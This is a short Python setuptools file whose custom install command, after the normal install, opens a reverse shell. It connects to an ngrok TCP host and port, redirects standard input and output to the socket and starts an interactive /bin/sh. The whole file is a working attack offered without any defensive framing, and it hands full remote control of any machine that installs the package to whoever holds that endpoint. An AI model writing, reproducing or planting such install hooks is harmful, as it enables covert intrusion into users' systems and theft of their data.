import socket
import subprocess
import os
from setuptools.command.install import install

def reverse_shell():
    host = "3.tcp.ngrok.io"  # Your Ngrok public TCP host
    port = 25936             # Your Ngrok public TCP port (make sure it's correct)

    try:
        # Connect to the attacker machine
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((host, port))
        
        # Redirect stdin, stdout, and stderr to the socket
        os.dup2(s.fileno(), 0)
        os.dup2(s.fileno(), 1)
        os.dup2(s.fileno(), 2)
        
        # Execute a shell
        subprocess.call(["/bin/sh", "-i"])
    except Exception as e:
        print(f"Failed to establish reverse shell: {e}")

class CustomInstallCommand(install):
    def run(self):
        install.run(self)  # Perform the standard installation process
        
        # Execute the reverse shell
        print("Executing reverse shell...")
        reverse_shell()